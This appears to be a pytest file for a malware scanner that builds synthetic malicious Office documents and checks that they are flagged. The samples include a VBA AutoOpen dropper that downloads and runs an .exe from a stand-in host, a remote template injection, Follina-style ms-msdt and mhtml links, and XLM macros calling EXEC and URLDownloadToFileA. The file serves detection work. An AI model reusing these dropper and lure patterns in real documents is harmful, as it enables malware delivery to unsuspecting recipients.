"""Office documents: VBA macros, remote templates, RTF exploit objects. Generated harmless samples."""
import struct
import time

import pytest

from zscan import documents
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (make_zip, EICAR, build_cfb, build_doc_with_macros, build_ooxml, build_vba_project, ovba_compress,
                     rels, vba_source)


@pytest.fixture(scope="module")
def scanner():
    s = Scanner(YaraEngine(community=False))
    s.own_hashes = frozenset()
    return s


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def titles(rep):
    return [f.title for f in rep.findings]


# MS-OVBA 3.2 worked example: copy tokens of growing bit widths.
SPEC_IN = bytes.fromhex("012FB000236161616263646582660070616768696A01380861"
                        "6B6C00306D6E6F70067102700410727374757610777879"
                        "7A003C")
SPEC_OUT = b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"


def test_unpacking_the_example_of_the_specification_and_a_round_trip():
    assert documents.unpacked(SPEC_IN) == (SPEC_OUT, len(SPEC_IN), "")
    data = bytes(range(256)) * 40
    packed = ovba_compress(data)
    assert documents.unpacked(packed) == (data, len(packed), "")
    assert documents.unpacked(b"123" + packed, 3) == (data, len(packed) + 3, "")


@pytest.mark.parametrize("bad, out, end, trouble", [
    (b"", b"", 0, "not a compressed container"),
    (b"\x02abc", b"", 0, "not a compressed container"),
    (b"\x01\x00\x00", b"", 1, "bad chunk signature"),
    (b"\x01\xff\xbf\x01\xff\xff", b"", 6, "copy token points before the chunk"),
    (b"\x01\x02\xb0\x02ab\x00", b"a", 5, "truncated copy token"),
    (b"\x01\x02\xb0\x00ab\x02\xb0\x00cdef", b"abcd", 11, "bad chunk signature"),
])
def test_unpacking_garbage(bad, out, end, trouble):
    """What is in front of the damage is kept."""
    assert documents.unpacked(bad) == (out, end, trouble)


def test_unpacking_stops_at_a_limit():
    assert documents.unpacked(ovba_compress(b"a" * 10000), 0, 5000) == (b"a" * 5000, 1 + 2 * 4097, "expands past the size limit")


def copied(units: int, length: int) -> bytes:
    """A container of so many chunks, each one letter that is then repeated over and over."""
    chunk, room = b"\x02a" + struct.pack("<H", length - 3), 4096 - length
    assert 0 < length <= 4096 and room >= 0
    return b"\x01" + (struct.pack("<H", 0xB000 | (len(chunk) + 2 - 3)) + chunk) * units


def test_copies_that_overlap_themselves():
    for length in (3, 17, 100, 4000):
        assert documents.unpacked(copied(3, length))[0] == (b"a" * (length + 1)) * 3
    twice = b"\x01" + struct.pack("<H", 0xB000 | (6 + 2 - 3)) + b"\x08abc" + struct.pack("<H", 2 << 12 | 5)      # "abc", then 8 bytes from 3 back
    assert documents.unpacked(twice) == (b"abc" + b"abcabcab", len(twice), "")


DROPPER = ('Sub AutoOpen()\r\n'
           '  Set x = CreateObject("MSXML2.XMLHTTP")\r\n'
           '  x.Open "GET", "http://203.0.113.9/a.exe", False\r\n'
           '  Shell Environ("TEMP") & "\\a.exe"\r\n'
           'End Sub\r\n')


def test_auto_run_downloader_macro_is_flagged(scanner, tmp_path):
    doc = build_doc_with_macros({"NewMacros": vba_source(DROPPER, "NewMacros")})
    rep = scan(scanner, tmp_path, "invoice.doc", doc)
    assert rep.verdict == "suspicious" or rep.verdict == "malicious"
    found = [f for f in rep.findings if f.source == "macro" and f.severity == 4]
    assert found and "downloads" in found[0].title and "starts programs" in found[0].title
    assert any(c.path.endswith("!Macros/VBA/NewMacros") for c in rep.children)


def test_macro_source_goes_through_yara(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source("' " + EICAR.decode() + "\r\n")})
    rep = scan(scanner, tmp_path, "test.doc", doc)
    assert rep.verdict == "malicious"
    assert any("EICAR" in t for c in rep.children for t in titles(c))


def test_harmless_macro_is_clean(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source("Sub FormatTable()\r\n  Selection.Font.Bold = True\r\nEnd Sub\r\n")})
    rep = scan(scanner, tmp_path, "report.doc", doc)
    assert rep.verdict == "clean"
    assert "Document contains VBA macros" in titles(rep)


def test_macros_found_without_a_dir_stream(scanner, tmp_path):
    doc = build_doc_with_macros({"Module1": vba_source(DROPPER)}, with_dir=False)
    rep = scan(scanner, tmp_path, "nodir.doc", doc)
    assert any(f.source == "macro" and f.severity == 4 for f in rep.findings)


def project(**modules: bytes) -> bytes:
    """A document with modules as they are stored, and nothing that says where their source starts."""
    return build_cfb({"Macros": {"VBA": {name: data.ljust(4096, b"\0") for name, data in modules.items()}}})


LONG = vba_source(DROPPER + "".join(f"' rest {i}\r\n" for i in range(2000)))
THIRD = 1 + 2 * 4097        # where its third chunk starts, once it is packed


def test_a_module_that_is_damaged_further_on():
    """What was read up to there is kept: it may be all of the macro."""
    source, packed, third = LONG, ovba_compress(LONG), THIRD
    found = documents.extract_vba(project(Module1=b"\0" * 50 + packed[:third] + b"\xff\xff" + packed[third + 2:]))
    assert found.modules == [("Macros/VBA/Module1", source[:2 * 3640])]
    assert found.notes == ["VBA module Module1: only partly readable"]
    data = build_doc_with_macros({"Module1": source})                   # and where the project says where it starts
    at = data.index(packed[third - 100:third + 100]) + 100
    assert documents.extract_vba(data[:at] + b"\xff\xff" + data[at + 2:]).modules == found.modules


def test_several_damaged_sources():
    """A short piece in front must not stand for the macro behind it."""
    short = b"Attribute VB_Name = 1\r\n"
    decoy = ovba_compress(short) + b"\xff" * 10
    found = documents.extract_vba(project(Module1=decoy + ovba_compress(LONG)[:THIRD] + b"\xff" * 10 + decoy))
    assert [text for _name, text in found.modules] == [b"\r\n".join([short, LONG[:2 * 3640], short])]


def dir_stream(**offsets: int) -> bytes:
    """What a project says about its modules: their streams, and where their source starts there."""
    return ovba_compress(b"".join(struct.pack("<HI", 0x1A, len(n)) + n.encode() + struct.pack("<HIIHI", 0x31, 4, at, 0x2B, 0)
                                  for n, at in offsets.items()))


def stored(dir_: bytes, **modules: bytes) -> list[bytes]:
    """The sources that are found in a document with that dir stream."""
    return [text for _name, text in documents.extract_vba(build_cfb({"Macros": {"VBA": {"dir": dir_, **modules}}})).modules]


def test_wrong_words_about_where_the_source_starts():
    """The source is looked for then, wherever it is."""
    source = vba_source(DROPPER)
    data = b"cache" * 100 + ovba_compress(source)
    assert stored(dir_stream(Module1=500), Module1=data) == [source]
    for wrong in (0, 499, 501, len(data) - 1, len(data), len(data) + 1, 0xFFFFFFFF):
        assert stored(dir_stream(Module1=wrong), Module1=data) == [source], wrong


def test_the_right_source_of_several():
    """The one that the project names. If it names none, all of them are of interest."""
    source, decoy = vba_source(DROPPER), vba_source("' nothing here\r\n")
    first = ovba_compress(decoy) + b"\xff" * 9
    data = first + ovba_compress(source)
    assert stored(dir_stream(Module1=len(first)), Module1=data) == [source]
    assert stored(dir_stream(MODULE1=len(first)), module1=data) == [source]         # names ignore case
    assert stored(dir_stream(Other=0), Module1=data) == [decoy + b"\r\n" + source]
    assert stored(dir_stream(Module1=7), Module1=data + b"\xff" * 9 + ovba_compress(decoy)) == [
        decoy + b"\r\n" + source + b"\r\n" + decoy]


def test_a_damaged_list_of_the_modules():
    """What is said before the damage still counts."""
    source, decoy = vba_source(DROPPER), vba_source("' nothing here\r\n")
    first = ovba_compress(decoy) + b"\xff" * 9
    assert stored(dir_stream(Module1=len(first)) + b"\xff" * 9, Module1=first + ovba_compress(source)) == [source]


EMPTY = b"\x00\xb0\x00"                                                  # a chunk with nothing in it


@pytest.mark.parametrize("stream", [
    b"\x01\x00\xb0\x00Attribut" * 250_000,                             # it ends at once
    b"\x01\x08\xb0\x00Attribut" * 250_000,                             # one chunk, and then the next beginning
    b"\x01\x05\x30\x00Attribut".ljust(4096, b"x") * 700,
    b"".join(b"\x01" + struct.pack("<H", 0xB000 | (4092 - 12 * i - 1 - 3)) + b"\x00Attribut" for i in range(340)).ljust(4092)
    + EMPTY * 1_000_000,                                                # many beginnings, and all go on with the same
    b"\x01\x08\xb0\x00Attribut\xff" * 200_000 + b"\0" * 600_000 + b"x",  # ends, or zeros up to a last letter
    b"\x01\x08\xb0\x00Attribut".ljust(120, b"\0") * 25_000,              # zeros up to the next
], ids=["ends", "one chunk", "stored", "one end", "zeros", "zeros between"])
def test_looking_for_macro_source_is_quick(stream):
    start = time.perf_counter()
    documents.extract_vba(project(Module1=stream))
    assert time.perf_counter() - start < 3


def test_the_time_for_all_modules_together_is_limited(monkeypatch):
    monkeypatch.setattr(documents, "MAX_ALL_SOURCE", 100_000)
    many = b"\x01\x08\xb0\x00Attribut\xff" * 5000
    found = documents.extract_vba(project(**{f"M{i}": many for i in range(50)}, Z=ovba_compress(vba_source(DROPPER))))
    assert found.modules == [("Macros/VBA/M0", b"\r\n".join([b"Attribut"] * 1000))]
    assert found.notes == ["VBA module M0: only partly readable", "more than 0 MB of VBA source: the rest not checked"]


def test_very_much_macro_source(monkeypatch):
    """Five hundred modules of 4 MB each fit in a small file. Only so much of them is unpacked."""
    monkeypatch.setattr(documents, "MAX_ALL_SOURCE", 3_000_000)
    modules = {f"M{i}": copied(250, 4000) for i in range(20)}
    found = documents.extract_vba(build_cfb({"Macros": {"VBA": {"dir": dir_stream(**dict.fromkeys(modules, 0)), **modules}}}))
    assert 3_000_000 <= sum(len(text) for _name, text in found.modules) < 4_100_000 and len(found.modules) == 3
    assert found.notes == ["more than 2 MB of VBA source: the rest not checked"]


def test_docm_vba_project_inside_the_zip(scanner, tmp_path):
    vba_bin = build_cfb(build_vba_project({"ThisDocument": vba_source(DROPPER, "ThisDocument")}))
    docm = build_ooxml({"word/document.xml": b"<w:document/>", "word/vbaProject.bin": vba_bin})
    rep = scan(scanner, tmp_path, "letter.docm", docm)
    assert rep.verdict != "clean"
    assert any(n.path.endswith("vbaProject.bin!VBA/ThisDocument") for n in rep.iter_tree())


def test_damaged_ole_is_noted_not_crashed(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "broken.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\xff" * 600)
    assert rep.verdict in ("clean", "suspicious")
    assert any("OLE structure unreadable" in u for u in rep.unscanned)


TEMPLATE = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
PLAIN = f'<Relationship Id="r1" Type="{TEMPLATE}" Target="http://203.0.113.7/t.dotm" TargetMode="External"/>'


@pytest.mark.parametrize("written", [
    PLAIN,
    PLAIN.replace("<Rel", "<p:Rel"),                                    # under a namespace prefix
    PLAIN.replace('"', "'"),                                            # in single quotes
    PLAIN.replace("http:", "&#104;ttp&#x3a;"),                          # with character references
    PLAIN.replace("<Relationship ", "<Relationship\n\t"),
    PLAIN.replace("<Relationship ", '<Relationship x:Target="a.dotm" x:TargetMode="Internal" '),    # decoys
    PLAIN.replace("/>", ' x:Target="a.dotm" x:TargetMode="Internal"/>'),
])
@pytest.mark.parametrize("codec", ["utf-8", "utf-16"])
def test_relationships_however_the_xml_is_written(written, codec):
    """Office reads the package's XML with a full parser."""
    p = "p:" if "p:Rel" in written else ""
    xml = (f'<?xml version="1.0" encoding="{codec}"?><{p}Relationships xmlns{":p" if p else ""}="http://schemas.'
           f'openxmlformats.org/package/2006/relationships" xmlns:x="urn:x">{written}</{p}Relationships>')
    for types, name in (("[Content_Types].xml", "word/_rels/settings.xml.rels"),
                        ("[content_types].xml", "word/_rels/settings.xml.RELS")):
        found = documents.ooxml_findings(make_zip({types: b"<Types/>", name: xml.encode(codec)}))
        assert [(f.title, f.severity) for f in found] == [("Document fetches a remote attachedtemplate when opened", 4)]


@pytest.mark.parametrize("typ,target,sev", [
    ("attachedTemplate", "https://203.0.113.7/t.dotm", 4),
    ("oleObject", "http://example.invalid/x.html!", 5),
    ("oleObject", "mhtml:http://example.invalid/x.html!x-usc:http://example.invalid/", 5),
    ("hyperlink", "ms-msdt:/id PCWDiagnostic", 5),
])
def test_ooxml_external_relationships(scanner, tmp_path, typ, target, sev):
    docx = build_ooxml({"word/document.xml": b"<w:document/>",
                        "word/_rels/settings.xml.rels": rels((typ, target, True))})
    rep = scan(scanner, tmp_path, "cv.docx", docx)
    assert max(f.severity for f in rep.findings if f.source == "document") == sev


def test_ordinary_external_links_are_fine(scanner, tmp_path):
    docx = build_ooxml({"word/document.xml": b"<w:document/>",
                        "word/_rels/document.xml.rels": rels(("hyperlink", "https://example.com/", True),
                                                             ("styles", "styles.xml", False))})
    rep = scan(scanner, tmp_path, "plain.docx", docx)
    assert not [f for f in rep.findings if f.source == "document"]
    assert rep.verdict == "clean"


def test_rtf_equation_editor_and_objupdate(scanner, tmp_path):
    rtf = (b"{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000"
           b"0b000000\n4571756174\n696f6e2e3300}}}")
    rep = scan(scanner, tmp_path, "order.rtf", rtf)
    assert rep.file_type == "rtf"
    assert "RTF with an Equation Editor object" in titles(rep)
    assert "RTF object set to update itself on opening" in titles(rep)
    assert rep.verdict != "clean"
    plain = scan(scanner, tmp_path, "letter.rtf", b"{\\rtf1\\ansi Dear reader,\\par}")
    assert plain.verdict == "clean"


def test_module_offsets_handles_project_version_quirk():
    import struct
    body = (struct.pack("<HIIH", 0x0009, 4, 1, 2) + struct.pack("<HI", 0x001A, 2) + b"M1"
            + struct.pack("<HI", 0x0031, 4) + struct.pack("<I", 77) + struct.pack("<HI", 0x0010, 0))
    assert documents.module_offsets(body) == {"M1": 77}


# ---------------------------------------------------------------- Excel 4.0 macros

def test_xls_very_hidden_auto_open_xlm(scanner, tmp_path):
    from samples import build_xls
    xls = build_xls([("Sheet1", 0, 0), ("Macro1", 2, 1)], auto_open=True,
                    formulas=b"\x17\x12\x00URLDownloadToFileA(")
    rep = scan(scanner, tmp_path, "invoice.xls", xls)
    t = titles(rep)
    assert "Workbook contains Excel 4.0 (XLM) macro sheets" in t
    assert "Excel 4.0 macro sheet is hidden" in t
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in t
    assert rep.verdict != "clean"


def test_xls_without_macro_sheets_is_quiet(scanner, tmp_path):
    from samples import build_xls
    rep = scan(scanner, tmp_path, "budget.xls", build_xls([("Sheet1", 0, 0), ("Old", 1, 0)]))
    assert not [f for f in rep.findings if f.source == "macro"] and rep.verdict == "clean"


def test_xlsm_macro_sheet(scanner, tmp_path):
    wb = (b'<workbook xmlns:r="r"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/>'
          b'<sheet name="Nothing" sheetId="2" state="veryHidden" r:id="rId2"/></sheets>'
          b'<definedNames><definedName name="_xlnm.Auto_Open">Nothing!$A$1</definedName></definedNames></workbook>')
    rels = (b'<Relationships><Relationship Id="rId1" Type="http://x/worksheet" Target="worksheets/sheet1.xml"/>'
            b'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" '
            b'Target="macrosheets/sheet1.xml"/></Relationships>')
    sheet = b'<xm:macrosheet><c><f>EXEC("cmd /c calc")</f></c><c><f>HALT()</f></c></xm:macrosheet>'
    xlsm = build_ooxml({"xl/workbook.xml": wb, "xl/_rels/workbook.xml.rels": rels,
                        "xl/worksheets/sheet1.xml": b"<worksheet/>", "xl/macrosheets/sheet1.xml": sheet})
    rep = scan(scanner, tmp_path, "report.xlsm", xlsm)
    found = {f.title: f.detail for f in rep.findings if f.source == "macro"}
    assert found["Workbook contains Excel 4.0 (XLM) macro sheets"] == "Nothing (very hidden)"
    assert found["Excel 4.0 macro sheet is hidden"].startswith("Nothing:")
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in found
    assert found["Excel 4.0 macros call programs, DLLs or downloads"] == "EXEC"
    plain = build_ooxml({"xl/workbook.xml": b"<workbook/>", "xl/worksheets/sheet1.xml": b"<worksheet/>"})
    assert not [f for f in scan(scanner, tmp_path, "plain.xlsx", plain).findings if f.source == "macro"]


XLM_WORKBOOK = ("<x:workbook xmlns:x='x' xmlns:r='http://schemas.openxmlformats.org/officeDocument/2006/relationships'>"
                "<x:sheets><x:sheet name='No&#116;hing' sheetId='2' x:state='visible' state='veryHidden' x:id='rId1' "
                "r:id = 'rId2'/></x:sheets><x:definedNames><x:definedName\nname='_xlnm.&#65;uto_Open'>Nothing!$A$1"
                "</x:definedName></x:definedNames></x:workbook>")
XLM_RELS = ("<p:Relationships xmlns:p='p'><p:Relationship Id='rId2' Target='macrosheets/sheet1.xml' "
            "Type='http://schemas.microsoft.com/office/2006/relationships/xl&#77;acrosheet'/></p:Relationships>")
XLM_SHEET = '<xm:macrosheet><c><f>&#69;XEC("cmd /c calc")</f></c></xm:macrosheet>'


@pytest.mark.parametrize("encoding", ["utf-8", "utf-16"])
def test_macro_sheets_however_the_xml_is_written(encoding):
    """Prefixes, single quotes, character references and UTF-16 are all the same to Excel."""
    data = build_ooxml({"xl/workbook.xml": XLM_WORKBOOK.encode(encoding), "xl/_rels/workbook.xml.rels": XLM_RELS.encode(encoding),
                        "xl/macrosheets/sheet1.xml": XLM_SHEET.encode(encoding)})
    found = {f.title: f.detail for f in documents.ooxml_findings(data)}
    assert found["Workbook contains Excel 4.0 (XLM) macro sheets"] == "Nothing (very hidden)"
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" in found
    assert found["Excel 4.0 macros call programs, DLLs or downloads"] == "EXEC"


def test_only_a_defined_name_makes_macros_run_on_opening():
    data = build_ooxml({"xl/workbook.xml": b"<workbook><sheets/><definedNames><definedName name='Not_Auto_Open' comment='name=\"Auto_Open\"'>"
                                           b"1</definedName></definedNames></workbook>",
                        "xl/macrosheets/sheet1.xml": b"<xm:macrosheet/>"})
    assert "Excel 4.0 macros run when the workbook opens (Auto_Open)" not in {f.title for f in documents.ooxml_findings(data)}

